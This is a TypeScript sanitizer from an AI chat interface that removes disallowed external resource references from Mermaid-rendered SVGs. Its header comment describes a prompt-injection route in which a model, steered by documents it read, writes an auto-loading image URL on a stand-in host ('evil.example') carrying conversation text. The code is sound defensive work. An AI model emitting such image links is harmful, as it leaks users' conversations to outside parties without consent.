import { cssFetchesOutside } from '../../../utils/svgSanitize';

/**
 * Which images a rendered document may load by itself.
 *
 * The chat renders what the model wrote, and the model writes what the
 * documents it read told it to. An image loads with no click, so
 * `![](https://evil.example/?q=<what it read>)` in a reply could send the
 * conversation off-site without anyone approving anything. In the chat an
 * image therefore loads only from where the chat's policy says (`chatImagePolicy.ts`),
 * and anything else becomes a link the reader can choose to open.
 */

/** Attributes that name a resource by URL. */
const RESOURCE_ATTRIBUTES = new Set(['href', 'xlink:href', 'src', 'poster', 'background', 'data']);

/**
 * A diagram's SVG with every resource reference `allow` refuses taken out.
 *
 * Mermaid draws `A@{ img: "https://..." }` as `<image href>`, and turns a
 * `style` or `classDef` line into a `style` attribute and a rule in the
 * diagram's `<style>`. References inside the document (`#id`) stay: markers
 * and gradients are drawn with them. A link (`<a href>`) stays too: it needs
 * a click, like a link in the text. A `<style>` that would fetch anything is
 * dropped whole; mermaid's own never does, so only a diagram that asked for a
 * URL loses its colors. The CSS is read by `cssFetchesOutside`
 * (svgSanitize.ts), which refuses a CSS escape rather than decoding it.
 */
export const withoutDisallowedSvgResources = (svg: string, allow: (src: string) => boolean): string => {
    if (!svg) return svg;
    const doc = new DOMParser().parseFromString(svg, 'text/html');
    const permitted = (value: string) => {
        const target = value.trim();
        return target.startsWith('#') || allow(target);
    };
    const cssFetches = (css: string) => cssFetchesOutside(css, permitted);

    for (const element of Array.from(doc.body.querySelectorAll('*'))) {
        const tag = element.localName.toLowerCase();
        if (tag === 'style') {
            if (cssFetches(element.textContent ?? '')) element.remove();
            continue;
        }
        for (const attr of Array.from(element.attributes)) {
            const name = attr.name.toLowerCase();
            if (name === 'srcset') {
                element.removeAttribute(attr.name);
            } else if (RESOURCE_ATTRIBUTES.has(name)) {
                if (tag !== 'a' && !permitted(attr.value)) element.removeAttribute(attr.name);
            } else if (cssFetches(attr.value)) {
                element.removeAttribute(attr.name);
            }
        }
    }
    return doc.body.innerHTML;
};
